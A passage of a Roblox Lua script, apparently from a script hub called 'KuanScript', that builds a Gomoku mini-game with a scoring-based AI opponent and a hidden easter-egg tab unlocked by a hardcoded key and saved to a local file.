                    if isMinimized then
                        main.Size = UDim2.new(0, uiWidth, 0, 40)
                        boardFrame.Visible = false
                        statusText.Visible = false
                        minBtn.Text = "□"
                    else
                        main.Size = UDim2.new(0, uiWidth, 0, uiHeight)
                        boardFrame.Visible = true
                        statusText.Visible = true
                        minBtn.Text = "—"
                    end
                end)
                local grid = Instance.new("UIGridLayout", boardFrame)
                grid.CellSize = UDim2.new(0, cellSize, 0, cellSize)
                grid.CellPadding = UDim2.new(0, 0, 0, 0)
                local boardData = {}
                local dots = {}
                local isPlayerTurn = true
                local gameOver = false
                local function checkWin(player)
                    local dirs = {{1,0}, {0,1}, {1,1}, {1,-1}}
                    for r = 1, boardSize do
                        for c = 1, boardSize do
                            if boardData[r][c] == player then
                                for _, d in ipairs(dirs) do
                                    local count = 1
                                    for i = 1, winCount - 1 do
                                        local nr, nc = r + d[1]*i, c + d[2]*i
                                        if nr >= 1 and nr <= boardSize and nc >= 1 and nc <= boardSize and boardData[nr][nc] == player then
                                            count = count + 1
                                        else break end
                                    end
                                    if count >= winCount then return true end
                                end
                            end
                        end
                    end
                    return false
                end
                local function checkDraw()
                    for r = 1, boardSize do
                        for c = 1, boardSize do
                            if boardData[r][c] == 0 then return false end
                        end
                    end
                    return true
                end
                local function evaluatePoint(r, c, player)
                    local score = 0
                    local dirs = {{1,0}, {0,1}, {1,1}, {1,-1}}
                    for _, d in ipairs(dirs) do
                        local count = 1
                        local block1, block2 = 0, 0
                        for i = 1, winCount - 1 do
                            local nr, nc = r + d[1]*i, c + d[2]*i
                            if nr < 1 or nr > boardSize or nc < 1 or nc > boardSize then
                                block1 = block1 + 1 break
                            elseif boardData[nr][nc] == player then
                                count = count + 1
                            elseif boardData[nr][nc] == 0 then
                                break
                            else
                                block1 = block1 + 1 break
                            end
                        end
                        for i = 1, winCount - 1 do
                            local nr, nc = r - d[1]*i, c - d[2]*i
                            if nr < 1 or nr > boardSize or nc < 1 or nc > boardSize then
                                block2 = block2 + 1 break
                            elseif boardData[nr][nc] == player then
                                count = count + 1
                            elseif boardData[nr][nc] == 0 then
                                break
                            else
                                block2 = block2 + 1 break
                            end
                        end
                        if count >= winCount then score = score + 100000
                        elseif count == winCount - 1 then
                            if block1 == 0 and block2 == 0 then score = score + 10000
                            elseif block1 == 0 or block2 == 0 then score = score + 1000 end
                        elseif count == winCount - 2 then
                            if block1 == 0 and block2 == 0 then score = score + 1000
                            elseif block1 == 0 or block2 == 0 then score = score + 100 end
                        end
                    end
                    return score
                end
                local function placePiece(r, c, player)
                    boardData[r][c] = player
                    dots[r][c].BackgroundTransparency = 0
                    dots[r][c].BackgroundColor3 = (player == 1) and Color3.fromRGB(20, 20, 20) or Color3.fromRGB(255, 255, 255)
                    if checkWin(player) then
                        gameOver = true
                        if player == 1 then
                            statusText.Text = "🎉 你赢了！"
                            statusText.TextColor3 = Color3.fromRGB(0, 255, 128)
                        else
                            statusText.Text = "💀 AI 赢了！"
                            statusText.TextColor3 = Color3.fromRGB(255, 100, 100)
                        end
                        return true
                    elseif checkDraw() then
                        gameOver = true
                        statusText.Text = "🤝 平局！"
                        statusText.TextColor3 = Color3.fromRGB(255, 255, 0)
                        return true
                    end
                    return false
                end
                local function aiMove()
                    if gameOver then return end
                    local bestScore = -math.huge
                    local bestR, bestC = -1, -1
                    for r = 1, boardSize do
                        for c = 1, boardSize do
                            if boardData[r][c] == 0 then
                                local aiScore = evaluatePoint(r, c, 2)
                                local playerScore = evaluatePoint(r, c, 1)
                                local totalScore
                                if mode == "easy" then totalScore = math.random() * 10
                                elseif mode == "hard" then totalScore = aiScore * 1.05 + playerScore
                                else totalScore = aiScore * 1.2 + playerScore * 1.1 end
                                if totalScore > bestScore then
                                    bestScore = totalScore
                                    bestR = r
                                    bestC = c
                                end
                            end
                        end
                    end
                    if bestR ~= -1 then
                        if not placePiece(bestR, bestC, 2) then
                            isPlayerTurn = true
                            statusText.Text = "你的回合"
                            statusText.TextColor3 = Color3.fromRGB(0, 255, 128)
                        end
                    end
                end
                for r = 1, boardSize do
                    boardData[r] = {}
                    dots[r] = {}
                    for c = 1, boardSize do
                        boardData[r][c] = 0
                        local cell = Instance.new("TextButton", boardFrame)
                        cell.BackgroundColor3 = Color3.fromRGB(230, 190, 140)
                        cell.BorderSizePixel = 1
                        cell.BorderColor3 = Color3.fromRGB(160, 120, 80)
                        cell.Text = ""
                        local dot = Instance.new("Frame", cell)
                        dot.Size = UDim2.new(0, cellSize - 10, 0, cellSize - 10)
                        dot.Position = UDim2.new(0.5, -(cellSize - 10)/2, 0.5, -(cellSize - 10)/2)
                        dot.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
                        dot.BackgroundTransparency = 1
                        Instance.new("UICorner", dot).CornerRadius = UDim.new(1, 0)
                        dots[r][c] = dot
                        cell.MouseButton1Click:Connect(function()
                            if not isPlayerTurn or gameOver or boardData[r][c] ~= 0 then return end
                            placePiece(r, c, 1)
                            if not gameOver then
                                isPlayerTurn = false
                                statusText.Text = "AI 思考中..."
                                statusText.TextColor3 = Color3.fromRGB(200, 200, 200)
                                task.delay(0.3, aiMove)
                            end
                        end)
                    end
                end
            end
        end

        local egg2State = { unlocked = false }
        local EGG2_FILE = "KuanScript/Egg2Unlocked.txt"
        pcall(function()
            if isfile and isfile(EGG2_FILE) then egg2State.unlocked = true end
        end)

        local eggTabCreated = false
        local eggSecRef = nil
        local egg2BtnAdded = false
        local addEgg2Button, ensureEggTab

        addEgg2Button = function()
            if egg2BtnAdded or not eggSecRef or not egg2State.unlocked then return end
            egg2BtnAdded = true
            pcall(function()
                eggSecRef:Button({ Name = "五子棋", Callback = function()
                    OpenGomokuGame()
                end })
            end)
        end

        ensureEggTab = function()
            if eggTabCreated and eggSecRef then
                if egg2State.unlocked then addEgg2Button() end
                return
            end
            pcall(function()
                local eggTab = Soundify(Window:Tab("彩蛋", "83701039519151"))
                local eggSec = eggTab:Section({
                    Name = "彩蛋",
                    SubName = "款脚本隐藏内容",
                    Logo = "83701039519151",
                    Collapsible = true,
                    Collapsed = false,
                })
                eggSecRef = eggSec
                eggTabCreated = true
                if egg2State.unlocked then addEgg2Button() end
            end)
        end

        if egg2State.unlocked then
            task.defer(ensureEggTab)
        end

        local shouldShowVerify = not egg2State.unlocked
        local sectionVerify = nil
        local verifyValue = ""
        local verifyInput = nil
        local verifyStatus = nil

        if shouldShowVerify then
            sectionVerify = tabOtherScripts:Section({
                Name = "管理员权限验证",
                SubName = "输入密钥以验证身份",
                Logo = "83701039519151",
                Collapsible = true,
                Collapsed = false,
            })
            verifyInput = sectionVerify:Textbox({
                Name = "输入密钥",
                Placeholder = "请输入...",
                Callback = function(v) verifyValue = tostring(v or "") end,
            })
            verifyStatus = sectionVerify:Label({ Name = "未验证" })
        end

        local function getInputText()
            if verifyValue and verifyValue ~= "" then return verifyValue end
            local t = ""
            if verifyInput then
                pcall(function() t = verifyInput:Get() end)
                if type(t) ~= "string" or t == "" then pcall(function() t = verifyInput.Value end) end
                if type(t) ~= "string" or t == "" then pcall(function() t = verifyInput.Text end) end
            end
            return tostring(t or "")
        end

        local function hideVerifyIfBothUnlocked()
            if egg2State.unlocked and sectionVerify then
                pcall(function() sectionVerify:Destroy() end)
                pcall(function() if sectionVerify.Container then sectionVerify.Container.Visible = false end end)
                pcall(function() if sectionVerify.Parent then sectionVerify.Parent.Visible = false end end)
                pcall(function() if sectionVerify.Frame then sectionVerify.Frame.Visible = false end end)
                pcall(function() if sectionVerify.Root then sectionVerify.Root.Visible = false end end)
                pcall(function() if sectionVerify.Main then sectionVerify.Main.Visible = false end end)
                pcall(function() if sectionVerify.Object then sectionVerify.Object.Visible = false end end)
                for _, v in pairs(sectionVerify) do
                    if typeof(v) == "Instance" and (v:IsA("GuiObject") or v:IsA("Frame")) then
                        pcall(function()
                            v.Visible = false
                            v.Size = UDim2.new(0,0,0,0)
                        end)
                    end
                end
                sectionVerify = nil
            end
        end

        if egg2State.unlocked then
            task.defer(hideVerifyIfBothUnlocked)
        end

        local function showConfirm2()
            local pg = LocalPlayer:WaitForChild("PlayerGui")
            local old = pg:FindFirstChild("KuanConfirm2Gui")
            if old then old:Destroy() end
            local gui = Instance.new("ScreenGui")
            gui.Name = "KuanConfirm2Gui"
            gui.ResetOnSpawn = false
            gui.DisplayOrder = 10002
            gui.Parent = pg
            local panel = Instance.new("Frame", gui)
            panel.Size = UDim2.new(0, 280, 0, 130)
            panel.Position = UDim2.new(0.5, -140, 0.5, -65)
            panel.BackgroundColor3 = Color3.fromRGB(35, 38, 46)
            panel.BorderSizePixel = 0
            Instance.new("UICorner", panel).CornerRadius = UDim.new(0, 10)
            local stroke = Instance.new("UIStroke", panel)
            stroke.Color = Color3.fromRGB(255, 100, 100)
            stroke.Thickness = 1.5
            local title = Instance.new("TextLabel", panel)
            title.Size = UDim2.new(1, -20, 0, 24)
            title.Position = UDim2.new(0, 10, 0, 10)
            title.BackgroundTransparency = 1
            title.Text = "确认解锁彩蛋？"
            title.TextColor3 = Color3.fromRGB(255, 150, 150)
            title.TextSize = 15
            title.Font = Enum.Font.GothamBold
            local desc = Instance.new("TextLabel", panel)
            desc.Size = UDim2.new(1, -20, 0, 30)
            desc.Position = UDim2.new(0, 10, 0, 38)
            desc.BackgroundTransparency = 1
            desc.Text = "解锁后彩蛋区会多出新内容"
            desc.TextColor3 = Color3.fromRGB(190, 200, 210)
            desc.TextSize = 12
            desc.Font = Enum.Font.GothamMedium
            local yesBtn = Instance.new("TextButton", panel)
            yesBtn.Size = UDim2.new(0, 115, 0, 32)
            yesBtn.Position = UDim2.new(0, 15, 1, -46)
            yesBtn.BackgroundColor3 = Color3.fromRGB(200, 50, 50)
            yesBtn.Text = "确定"
            yesBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
            yesBtn.TextSize = 13
            yesBtn.Font = Enum.Font.GothamBold
            Instance.new("UICorner", yesBtn).CornerRadius = UDim.new(0, 6)
            local noBtn = Instance.new("TextButton", panel)
            noBtn.Size = UDim2.new(0, 115, 0, 32)
            noBtn.Position = UDim2.new(1, -130, 1, -46)
            noBtn.BackgroundColor3 = Color3.fromRGB(80, 85, 95)
            noBtn.Text = "取消"
            noBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
            noBtn.TextSize = 13
            noBtn.Font = Enum.Font.GothamBold
            Instance.new("UICorner", noBtn).CornerRadius = UDim.new(0, 6)
            noBtn.MouseButton1Click:Connect(function() gui:Destroy() end)
            yesBtn.MouseButton1Click:Connect(function()
                pcall(function() gui:Destroy() end)
                if not egg2State.unlocked then
                    egg2State.unlocked = true
                    ensureEggTab()
                    addEgg2Button()
                    pcall(function()
                        if writefile then
                            if isfolder and makefolder and not isfolder("KuanScript") then makefolder("KuanScript") end
                            writefile(EGG2_FILE, "1")
                        end
                    end)
                    pcall(function()
                        game:GetService("StarterGui"):SetCore("SendNotification", {
                            Title = "五子棋彩蛋", Text = "解锁成功！彩蛋页已添加五子棋", Duration = 6,
                        })
                    end)
                end
                hideVerifyIfBothUnlocked()
            end)
        end

        if sectionVerify then
            sectionVerify:Button({ Name = "验证", Callback = function()
                local txt = getInputText():gsub("^%s*(.-)%s*$", "%1")
                if string.lower(txt) ~= "款nb" then
                    if string.lower(txt) == "款脚本" then
                        if verifyStatus then verifyStatus:Set("❌ 请输入「款nb」") end
                    else
                        if verifyStatus then verifyStatus:Set("❌ 密钥错误") end
                        pcall(function()
                            game:GetService("StarterGui"):SetCore("SendNotification", {
                                Title = "彩蛋", Text = "密钥错误", Duration = 3,
                            })
                        end)
                    end
                    return
                end
                if egg2State.unlocked then
                    pcall(function()
                        game:GetService("StarterGui"):SetCore("SendNotification", {
                            Title = "彩蛋", Text = "五子棋彩蛋已解锁。", Duration = 3,
                        })
                    end)
                    return
                end
                showConfirm2()
            end })
        end
    end
end

PlayExclusiveIntro(function()
    StartMain()
end)